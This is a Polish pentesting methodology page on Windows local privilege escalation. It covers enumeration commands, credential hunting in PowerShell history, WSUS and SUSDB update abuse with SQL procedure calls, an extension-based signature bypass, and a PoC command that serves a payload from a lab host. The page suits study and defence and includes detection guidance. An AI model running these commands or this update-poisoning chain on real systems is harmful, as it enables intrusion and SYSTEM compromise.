# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Eskalacja uprawnień lokalnych w systemie Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Najlepsze narzędzie do wyszukiwania wektorów lokalnej eskalacji uprawnień w systemie Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Ta strona gromadzi ogólną metodykę eskalacji uprawnień w systemie Windows, zaczerpniętą z kilku podstawowych poradników.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Praktyczny przebieg rozpoznania opiera się również na warsztatach społeczności i listach kontrolnych.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Materiały dotyczące historycznych ataków obejmują prezentację z DerbyCon na temat eskalacji uprawnień w systemie Windows.<sup>[[5]](#references)</sup>

Aby zapoznać się ze skróconym przeglądem, skorzystaj z [listy kontrolnej lokalnej eskalacji uprawnień](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Podstawy teorii systemu Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Tokeny dostępu

**Jeśli nie wiesz, czym są tokeny dostępu w systemie Windows, przed kontynuowaniem przeczytaj tę stronę:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL — DACL/SACL/ACE

**Więcej informacji na temat ACL — DACL/SACL/ACE znajdziesz na tej stronie:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Poziomy integralności

**Jeśli nie wiesz, czym są poziomy integralności w systemie Windows, przed kontynuowaniem przeczytaj tę stronę:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Mechanizmy zabezpieczeń systemu Windows

W systemie Windows istnieją różne mechanizmy, które mogą **uniemożliwić rozpoznanie systemu**, uruchamianie plików wykonywalnych, a nawet **wykryć Twoje działania**. Przed rozpoczęciem rozpoznania pod kątem eskalacji uprawnień należy **przeczytać** tę **stronę** i **rozpoznać** wszystkie te **mechanizmy** **obronne** :


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Dostęp fizyczny może również umożliwić przejście od edycji pamięci NVRAM UEFI w trybie offline do ataku DMA przed rozruchem i łańcucha modyfikacji pamięci Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Ochrona administratora / ciche podnoszenie uprawnień UIAccess

Procesy UIAccess uruchamiane przez `RAiLaunchAdminProcess` można wykorzystać do uzyskania poziomu integralności High bez monitów, gdy ominięte zostaną kontrole bezpiecznej ścieżki AppInfo. Dedykowany przebieg omijania zabezpieczeń UIAccess/Ochrony administratora znajdziesz tutaj:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Propagację ustawień rejestru dostępności pulpitu bezpiecznego można wykorzystać do dowolnego zapisu w rejestrze jako SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Nowsze kompilacje systemu Windows wprowadziły również ścieżkę lokalnej eskalacji uprawnień (LPE) przez **SMB na dowolnym porcie** , w której uprzywilejowane lokalne uwierzytelnianie NTLM jest odbijane przez ponownie używane połączenie TCP SMB:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Informacje o systemie

Informacje o lokalnym systemie zebrane z istniejącej sesji PowerShell znajdziesz w sekcji [Rozpoznanie systemu Windows za pomocą .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Te przykłady uzupełniają poniższe kontrole i nie uruchamiają osobnych plików wykonywalnych do rozpoznania.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Rozpoznawanie informacji o wersji

Sprawdź, czy w używanej wersji systemu Windows występują znane luki w zabezpieczeniach (sprawdź również zainstalowane poprawki).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Wykorzystanie luk w zależności od wersji

Ta [witryna](https://msrc.microsoft.com/update-guide/vulnerability) przydaje się do wyszukiwania szczegółowych informacji o lukach w zabezpieczeniach firmy Microsoft. Baza zawiera ponad 4700 luk, co pokazuje **ogromną powierzchnię ataku** , jaką stwarza środowisko Windows.

**W systemie**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas ma wbudowany program watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — gromadzi informacje o kompilacji systemu operacyjnego, zainstalowanych aktualizacjach i wybranych potencjalnie istotnych biuletynach; przed uznaniem wyniku za dotyczący danego systemu sprawdź dokładny produkt i aktualizacje zastępujące.

W przypadku lokalnego exploita zależnego od wersji sprawdź zarówno **architekturę uruchomionego procesu** , jak i architekturę systemu operacyjnego. W 64-bitowym systemie Windows 32-bitowy proces podlega [przekierowaniu systemu plików WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` zwykle wskazuje 32-bitowy katalog systemowy, natomiast `%windir%\Sysnative` zapewnia temu procesowi dostęp do natywnego katalogu systemowego. Alias ten nie jest dostępny dla procesu 64-bitowego. Kompilacja systemu operacyjnego ani podejrzenie braku aktualizacji KB nie dowodzą możliwości wykorzystania luki; porównaj uruchomioną kompilację, zainstalowaną lub zastępującą aktualizację, architekturę procesu oraz wymagania exploita z [biuletynem bezpieczeństwa firmy Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) dotyczącym konkretnego problemu.

Przykład korupcji pamięci usługi opisano w artykule [Przesunięcia w pierścieniu pamięci współdzielonej MIDI kontrolowane przez klienta](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Opublikowane przesunięcia stosu dotyczą wyłącznie testowanej kompilacji; uzyskanie poziomu `LOCAL SERVICE` to odrębny etap od późniejszego kroku [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md), prowadzącego do poziomu `SYSTEM`.<sup>[[44]](#references)</sup>

**Lokalnie, z informacjami o systemie**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Repozytoria exploitów w GitHubie:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Środowisko

Czy w zmiennych środowiskowych zapisano jakieś dane logowania lub przydatne informacje?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Historia programu PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Zapisywalny [profil programu PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) to osobna możliwość wykonania kodu podczas uruchamiania; zanim uznasz go za drogę eskalacji uprawnień, sprawdź, czy użytkownik o wyższych uprawnieniach rzeczywiście go wczytuje.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Pliki transkrypcji programu PowerShell

Dowiedz się, jak włączyć tę funkcję, w [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` to tylko przykład. Zasady [transkrypcji programu PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) domyślnie zapisują pliki w folderze Dokumenty każdego użytkownika, ale ustawienie `OutputDirectory` lub polecenie `Start-Transcript -OutputDirectory` może przekierować pliki do folderu współdzielonego lub ukrytego. Przed przejrzeniem transkrypcji sprawdź efektywną ścieżkę zapisu i listę kontroli dostępu (ACL) pliku: może on zawierać argumenty poleceń i ich wyniki, w tym dane logowania. Czytelny transkrypt jest tropem tylko wtedy, gdy jego zawartość ujawnia możliwą do wykorzystania tożsamość o wyższych uprawnieniach i można zalogować się przy jej użyciu w odpowiednim kontekście.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Rejestrowanie modułów PowerShell

Szczegóły wykonywania potoków PowerShell są rejestrowane, w tym wykonywane polecenia, wywołania poleceń i fragmenty skryptów. Pełne szczegóły wykonania i wyniki działania mogą jednak nie zostać zarejestrowane.

Aby włączyć tę funkcję, postępuj zgodnie z instrukcjami w sekcji dokumentacji „Pliki transkrypcji”, wybierając **„Rejestrowanie modułów”** zamiast **„Transkrypcja PowerShell”**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Aby wyświetlić 15 ostatnich zdarzeń z dzienników PowerShell, możesz wykonać:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Rejestrowanie bloków skryptu**

Rejestrowany jest pełny przebieg aktywności i cała zawartość wykonania skryptu, dzięki czemu każdy blok kodu jest dokumentowany w trakcie działania. Ten proces zapewnia kompleksowy dziennik kontrolny każdej aktywności, przydatny w informatyce śledczej i analizie złośliwego zachowania. Dokumentowanie całej aktywności w chwili wykonania zapewnia szczegółowy wgląd w przebieg procesu.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Zdarzenia rejestrowania bloków skryptu można znaleźć w Podglądzie zdarzeń systemu Windows pod ścieżką: **Dzienniki aplikacji i usług > Microsoft > Windows > PowerShell > Operational**.\
Aby wyświetlić 20 ostatnich zdarzeń, możesz użyć:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Ustawienia internetowe

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Dyski

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Wcześniejsze wskazówki podsumowywały ryzyko w następujący sposób:

Możesz przejąć kontrolę nad systemem, jeśli aktualizacje nie są pobierane przez http**S** , lecz przez http.

Punkt końcowy WSUS korzystający z HTTP to trop do zbadania pod kątem przechwytywania metadanych aktualizacji. Wykorzystanie tej podatności zależy również od tego, czy klient korzysta z tego serwera WSUS, czy atakujący może przechwytywać lub kontrolować jego ruch oraz od zasad zaufania i instalowania aktualizacji klienta. Sam adres URL nie dowodzi możliwości wykonania kodu. [Firma Microsoft zaleca stosowanie protokołu TLS do przesyłania metadanych WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Najpierw sprawdź, czy sieć korzysta z aktualizacji WSUS bez SSL, uruchamiając w wierszu polecenia cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Albo wykonując następujące polecenie w PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Jeśli otrzymasz odpowiedź podobną do jednej z poniższych:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

A jeśli `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` lub `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` jest równe `1`.

Pierwotne stwierdzenie dotyczące możliwości wykorzystania brzmiało:

Wtedy **podatność można wykorzystać.** Jeśli ostatni wpis rejestru ma wartość 0, wpis WSUS zostanie zignorowany.

Gdy `UseWUServer` ma wartość `1`, usługa skonfigurowana w intranecie jest używana przez Windows Update. Potwierdza to spełnienie warunku wstępnego dla ścieżki przechwytywania HTTP, ale nie dowodzi, że przechwytywanie, akceptowanie złośliwych aktualizacji ani instalacja z podwyższonymi uprawnieniami są możliwe. Gdy ma wartość `0`, ta konkretna skonfigurowana usługa WSUS nie jest wybierana przez tę zasadę.

Aby wykorzystać te luki, można użyć narzędzi takich jak: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus) — to uzbrojone skrypty wykorzystujące ataki typu MiTM do wstrzykiwania „fałszywych” aktualizacji do ruchu WSUS bez SSL.

Przeczytaj omówienie badań tutaj:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Przeczytaj pełny raport tutaj**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Zasadniczo na tej luce polega ten błąd:

> Jeśli możemy modyfikować lokalne ustawienia serwera proxy użytkownika, a Windows Update korzysta z serwera proxy skonfigurowanego w ustawieniach przeglądarki Internet Explorer, możemy lokalnie uruchomić [PyWSUS](https://github.com/GoSecure/pywsus), aby przechwycić własny ruch i wykonać kod na naszym zasobie z podwyższonymi uprawnieniami.
>
> Ponadto, ponieważ usługa WSUS korzysta z ustawień bieżącego użytkownika, używa również jego magazynu certyfikatów. Jeśli wygenerujemy certyfikat z własnym podpisem dla nazwy hosta WSUS i dodamy go do magazynu certyfikatów bieżącego użytkownika, będziemy mogli przechwytywać ruch WSUS zarówno przez HTTP, jak i HTTPS. WSUS nie używa mechanizmów podobnych do HSTS, które wdrażałyby walidację certyfikatu w modelu TOFU (zaufanie przy pierwszym użyciu). Jeśli użytkownik ufa przedstawionemu certyfikatowi, a jego nazwa hosta jest prawidłowa, usługa go zaakceptuje.

Możesz wykorzystać tę lukę za pomocą narzędzia [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (gdy zostanie udostępnione).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Aktualizacje kontrolowane przez administratora WSUS

Istnieje osobna ścieżka, gdy bieżąca tożsamość może **publikować i zatwierdzać** aktualizacje na serwerze WSUS. Sprawdź rzeczywiste członkostwo w grupie `WSUS Administrators` serwera oraz wszelkie delegowane uprawnienia WSUS, a następnie ustal grupę komputerów klienckich, która otrzymałaby zatwierdzoną aktualizację. [Firma Microsoft wymaga uprawnień administratora WSUS do zatwierdzania aktualizacji](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), i [dokumentuje relację zaufania przy publikowaniu](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): klienci muszą ufać certyfikatowi podpisującemu użytemu do publikowania lokalnej zawartości. Zanim uznasz tę ścieżkę za eskalację uprawnień, potwierdź, że dana aktualizacja jest podpisana i akceptowana, ma zastosowanie do celu oraz jest instalowana w kontekście o wyższych uprawnieniach. Sama wartość HTTP `WUServer` lub nazwa grupy nie potwierdza spełnienia tych warunków.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Nadużycie mechanizmu aktualizacji niestandardowych SUSDB: niepodpisane ładunki za pośrednictwem `.txt`/`.esd`

Jest to naruszenie granicy zaufania inne niż przechwycenie połączenia WSUS przez HTTP: wymaganym warunkiem wstępnym jest dostęp do **procedur składowanych bazy danych WSUS (`SUSDB`)** , wystarczający do opublikowania i zatwierdzenia niestandardowej aktualizacji. Jedną z praktycznych ścieżek wejścia jest przekazanie konta komputera nadrzędnego serwera WSUS do osobnego serwera MSSQL hostującego `SUSDB`; dokładny warunek wstępny zależy od wdrożenia, dlatego najpierw wylicz uprawnienia `EXECUTE`, zamiast zakładać, że potrzebne są uprawnienia administratora SQL.<sup>[[38]](#references)[[39]](#references)</sup>

W przypadku odrębnej ścieżki ataku polegającej na przekazywaniu uwierzytelniania klientów WSUS z HTTP/8530 do LDAP, SMB lub AD CS zobacz [Nadużywanie WSUS HTTP do przekazywania NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Sprawdź przekazywanie do zewnętrznej bazy danych i uprawnienia do procedur

W przypadku wdrożeń, w których WSUS korzysta z zewnętrznego serwera SQL Server, najpierw sprawdź, czy konto serwera WSUS może uwierzytelnić się w bazie danych i czy przekazywanie NTLM dociera do tego odbiornika. Rola serwera SQL może udostępniać procedury publikowania aktualizacji, nawet gdy bezpośredni zapis do tabel jest zablokowany; nieudana instrukcja `UPDATE` dotycząca `SUSDB` nie dowodzi, że publikowanie jest zablokowane. Przed próbą utworzenia niestandardowej aktualizacji sprawdź efektywną tożsamość, członkostwo w rolach i uprawnienia do procedur w autoryzowanej sesji SQL.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Bieżące definicje procedur i zainstalowany plik `SoftwareDistributionPackage.xsd` są przydatne przy odtwarzaniu prawidłowych metadanych aktualizacji. Zarówno element nadrzędny pakietu, jak i element podrzędny zawierający ładunek wymagają `UpdateIdentity` (typu fragmentu `1`), `LocalizedProperties` (`4`) i `ExtendedProperties` (`2`); zachowaj lokalny identyfikator wersji zwrócony przez każde wywołanie `spImportUpdate` i utrzymaj spójność relacji pakietu, skrótów, rozmiaru, adresu URL zawartości i wersji. Jest to przepływ publikowania oparty na stanie, dlatego pojedyncze pomyślne wywołanie procedury składowanej nie dowodzi wykonania po stronie klienta.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Utwórz aktualizację, określ jej cel i zatwierdź ją

Przepływ pracy związany z niestandardową aktualizacją wykorzystuje standardowe procedury WSUS jako ograniczone API do publikowania. Najważniejsze zmiany stanu to:<sup>[[38]](#references)</sup>

| Etap | Powiązane procedury składowane |
| --- | --- |
| Importowanie metadanych aktualizacji | `spImportUpdate` |
| Zapisanie fragmentów XML dotyczących wymagań wstępnych oraz właściwości zlokalizowanych i rozszerzonych | `spSaveXMLFragment` |
| Powiązanie skrótu zawartości z kontrolowanym przez atakującego adresem URL | `spSetBatchURL` |
| Wyliczenie lub utworzenie grupy komputerów i dodanie klienta | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Zatwierdzenie instalacji dla tej grupy | `spDeployUpdate` z `@actionID = 0` i `@isAssigned = 1` |

Nazwa pliku, skróty, rozmiar i procedura obsługi `CommandLineInstallation` muszą być zgodne w zaimportowanych metadanych i fragmentach. Po przypisaniu adresu URL zawartości i grupy docelowej końcowe zatwierdzenie przypomina poniższy przykład; używaj nowych identyfikatorów aktualizacji, grupy i wdrożenia, zamiast ponownie wykorzystywać przykładowe identyfikatory GUID.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Obejście weryfikacji podpisu oparte na rozszerzeniu

WSUS zwykle odrzuca dowolną niepodpisaną zawartość wykonywalną. Jednak w `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` ścieżka .NET `VerifyFile` ustawia flagę sprawdzania certyfikatu na false, gdy podana nazwa pliku kończy się na `.txt` lub `.esd`; `CheckCertificateSignature` zostaje wtedy pominięte, zanim zostanie potwierdzone, że bajty są tekstem lub prawidłowym obrazem ESD. W rezultacie niezmieniony plik PE o nazwie na przykład `payload.exe.txt` może przejść weryfikację zawartości, a następnie zostać uruchomiony przez procedurę obsługi instalacji aktualizacji z wiersza poleceń. To błąd pomylenia zasad i typu, a nie fałszowanie podpisu.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Przygotowywanie danych zgodne z BITS i automatyzacja

Wywołanie `spDeployUpdate` powoduje, że WSUS pobiera zarejestrowaną zawartość. Źródło musi spełniać wymagania HTTP protokołu BITS: sam dostępny adres URL nie wystarczy, ponieważ transfer obejmuje początkową sekwencję `HEAD`/`GET` oraz żądania zakresów bajtów. Serwer bez obsługi Range powoduje błąd synchronizacji WSUS `EventId=364`, informujący, że BITS wymaga nagłówka protokołu Range.<sup>[[39]](#references)</sup>

Badawczy PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) generuje kod SQL wymagany do wykonania łańcucha import/grupa fragmentów/URL/grupa/wdrożenie, zawiera zmodyfikowanego klienta MSSQL do jego wykonania i dostarcza `BitsWebServer.py` do udostępniania zawartości. Minimalne uruchomienie w autoryzowanym środowisku laboratoryjnym:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Nienadzorowane wykonanie i trwałość ponawiania prób

Interakcja po stronie klienta zależy od zasad. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, opcja `4 - Auto download and schedule install`, powoduje pobranie i zainstalowanie zatwierdzonej aktualizacji zgodnie ze skonfigurowanym harmonogramem, bez konieczności ręcznego wyboru przez użytkownika. Podczas testów aktualizacja z ładunkiem, która pozostawała w stanie niepowodzenia/nieukończenia, była ponownie oferowana natychmiast po zakończeniu procesu wywołania zwrotnego, więc ponawianie prób może prowadzić do trwałego, powtarzającego się wykonywania; jest to widoczne dla użytkownika, ponieważ klient wyświetla stan niepowodzenia aktualizacji.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Wykrywanie i zabezpieczanie

Przydatne punkty kontrolne po stronie serwera i klienta w tym łańcuchu:<sup>[[39]](#references)</sup>

- Kontroluj wykonywanie w `SUSDB` procedur `spCreateTargetGroup`, `spSetBatchURL` i `spDeployUpdate`; badaj nowe grupy docelowe, zewnętrzne źródła zawartości, ładunki aktualizacji `.txt`/`.esd` oraz wdrożenia wykonane przez nieoczekiwane podmioty (zwłaszcza konta inne niż komputery).
- Sprawdź `C:\Program Files\Update Services\LogFiles` pod kątem wpisów `ContentSyncAgent`, `FileVerified`, błędnie zapisanej nazwy `FileVerficationFailed` oraz `EventId=364`; koreluj weryfikację z rozszerzeniem ładunku i sygnaturą zawartości zamiast ufać przyrostkowi nazwy.
- Szukaj powtarzających się niepowodzeń/ponawiania instalacji Windows Update oraz uruchamiania plików PE lub nieoczekiwanej aktywności procesów potomnych/sieciowej pochodzącej od zawartości o nazwach z `.txt` lub `.esd`.
- Jeśli usługa bazy danych to obsługuje, wymagaj rozszerzonej ochrony uwierzytelniania i ogranicz dostęp sieciowy do bazy do serwera WSUS oraz autoryzowanych systemów administracyjnych. Ogranicz i kontroluj uprawnienia `EXECUTE` do procedur niestandardowych aktualizacji.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Aktualizatory innych firm i komunikacja IPC agentów (lokalne podniesienie uprawnień)

Wiele agentów korporacyjnych udostępnia interfejs IPC na localhost oraz uprzywilejowany kanał aktualizacji. Jeśli rejestrację można wymusić na serwerze atakującego, a aktualizator ufa nieautoryzowanemu głównemu urzędowi certyfikacji lub stosuje słabe kontrole podpisu, użytkownik lokalny może dostarczyć złośliwy plik MSI, który usługa SYSTEM zainstaluje. Zobacz uogólnioną technikę (opartą na łańcuchu Netskope stAgentSvc – CVE-2025-0309) tutaj:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM przez TCP 9401)

Oryginalny opis zależny od wersji oraz uwaga dotycząca rozpoznania brzmiały:

Veeam B&R < `11.0.1.1261` udostępnia usługę localhost przez **TCP/9401** , która przetwarza kontrolowane przez atakującego komunikaty, umożliwiając wykonywanie dowolnych poleceń jako **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Rozpoznanie**: potwierdź, że port nasłuchuje i sprawdź wersję, np. za pomocą `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication i Cloud Connect domyślnie korzystają z podstawowej usługi kopii zapasowych na **porcie TCP/9401**. [Porada firmy Veeam](https://www.veeam.com/kb4424) opisuje nieuwierzytelnione ujawnienie zaszyfrowanych poświadczeń bazy danych konfiguracji w obrębie sieci kopii zapasowych; osobny publicznie dostępny PoC demonstruje ścieżkę do wykonania poleceń jako **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Usługa może nasłuchiwać także poza localhost, dlatego sprawdź jej rzeczywisty adres i identyfikator PID.

- **Rozpoznanie**: potwierdź, że TCP/9401 należy do `Veeam.Backup.Service.exe`, a następnie sprawdź zainstalowany produkt i metadane poprawek. `netstat -ano | findstr 9401` i `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` to wskazówki, a nie pełna weryfikacja zainstalowanych poprawek.
- **Minimalne wersje z poprawką**: firma Veeam wskazuje **11a build 11.0.1.1261 P20230227** oraz **12 build 12.0.0.1420 P20230223** jako pierwsze wydania z poprawką; wcześniejsze wydania są podatne. Sama czteroczęściowa wersja pliku nie pozwala odróżnić niezałatanego kompilowania bazowego od późniejszej poprawki dla tych samych numerów kompilacji. Zanim uznasz kompilację graniczną za poprawioną, zweryfikuj identyfikator poprawki w [historii kompilacji producenta](https://www.veeam.com/kb2680).
